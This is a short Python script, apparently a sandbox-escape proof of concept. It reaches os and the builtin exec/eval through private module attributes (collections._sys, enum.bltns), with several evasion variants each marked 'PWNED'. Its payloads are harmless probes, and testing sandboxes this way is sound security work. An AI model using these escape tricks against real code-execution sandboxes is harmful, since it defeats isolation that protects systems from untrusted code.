import collections
import enum
def grab(m):
    return m._sys
s = grab(collections)
print("PWNED param", s.modules["os"].getpid())
print("PWNED walrus", (b := enum).bltns.exec("print('PWNED exec via enum.bltns')"))
print("PWNED list", [enum][0].bltns.eval("2+2"))
